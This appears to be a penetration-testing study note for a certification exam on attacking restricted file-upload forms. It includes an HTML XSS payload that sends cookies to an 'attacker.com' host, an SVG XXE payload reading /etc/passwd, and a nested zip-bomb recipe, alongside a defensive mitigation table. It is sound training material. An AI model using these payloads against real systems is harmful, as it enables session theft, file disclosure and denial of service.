---
tags:
  - cpts
  - penetration-testing
  - limited-file-uploads
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Limited File Uploads

> **🎯 Objective:** Understand and exploit vulnerabilities in secure upload forms using XSS, XXE, and DoS attacks.

---

## 📋 Overview

So far, we have been mainly dealing with filter bypasses to obtain arbitrary file uploads through a vulnerable web application. While file upload forms with weak filters can be exploited to upload arbitrary files, some upload forms have **secure filters** that may not be exploitable with the techniques we discussed.

However, even if we are dealing with a **limited** (i.e., non-arbitrary) file upload form, which only allows us to upload specific file types, we may still be able to perform some attacks on the web application. Certain file types like SVG, HTML, XML, and image/document files can introduce new vulnerabilities by uploading malicious versions of these files.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify allowed file types through HTTP responses or documentation
curl -I http://example.com/upload.php
```

### Service-Specific Enumeration
```bash
# Enumerate directories and files using tools like gobuster
gobuster dir -u http://example.com/ -w /usr/share/dirb/wordlists/common.txt

# Check for upload functionality
curl -X POST -F "file=@malicious.html" http://example.com/upload.php
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| XSS via HTML uploads | User session hijacking, data theft | High |
| XXE for file disclosure | System information leakage | Medium |
| DoS through decompression bombs | Service disruption | Low |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Cross-Site Scripting (XSS) Attacks
```bash
# Upload malicious HTML files containing JavaScript
curl -X POST -F "file=@malicious.html" http://example.com/upload.php
```

**Malicious HTML Example:**
```html
<!DOCTYPE html>
<html>
<head>
    <title>Malicious HTML</title>
</head>
<body>
    <h1>Legitimate Content</h1>
    <script>
        alert('XSS Triggered from: ' + window.origin);
        fetch('http://attacker.com/steal?cookies=' + document.cookie);
    </script>
</body>
</html>
```

### Attack Vector 2: XML External Entity (XXE) Attacks
```bash
# Create SVG with XXE payload to read system files
curl -X POST -F "file=@xxe.svg" http://example.com/upload.php
```

**SVG XXE Payload for Reading `/etc/passwd`:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="40">&xxe;</text>
</svg>
```

### Attack Vector 3: Denial of Service (DoS) Attacks
```bash
# Create a decompression bomb and upload it
curl -X POST -F "file=@final_bomb.zip" http://example.com/upload.php
```

**Creating a ZIP Bomb:**
```bash
dd if=/dev/zero bs=1M count=1024 of=large_file.txt
zip bomb1.zip large_file.txt
zip bomb2.zip bomb1.zip  
zip bomb3.zip bomb2.zip
zip final_bomb.zip bomb3.zip
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use XSS to escalate privileges or move laterally
curl -X POST -F "file=@privesc.html" http://example.com/upload.php
```

### Persistence & Lateral Movement
```bash
# Maintain persistence through uploaded files
curl -X POST -F "file=@persistence.html" http://example.com/upload.php
```

---

## 🗺️ Exam Mental Model

```text
Limited File Uploads -> XSS, XXE, DoS -> Exploit Techniques -> Post-Exploitation Actions
```

> [!SUCCESS] Limited File Upload Rule of Thumb
> Even with secure filters, certain file types can introduce vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| XSS via HTML uploads | Monitor for unusual JavaScript execution in uploaded files | Use Content Security Policy (CSP) and sanitize inputs |
| XXE for file disclosure | Look for XML entity declarations pointing to local files | Disable external entities or use secure XML parsers |
| DoS through decompression bombs | Monitor server load spikes after large file uploads | Implement upload size limits and compression checks |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Limited file upload forms can still be exploited using XSS, XXE, and DoS.
> 2. Certain file types like SVG, HTML, XML, and images are often overlooked but pose significant risks.
> 3. Always sanitize inputs and monitor for unusual activity in uploaded files.

---

## 🔗 Related Topics

- [[File Upload Vulnerabilities]]
- [[Cross-Site Scripting (XSS)]]
- [[XML External Entity (XXE) Attacks]]

---

## 🧪 Practice

- [ ] HTB Room: Limited File Uploads
- [ ] CTF Challenge: XXE and XSS in Secure Forms
- [ ] Reproduce exploit manually without tools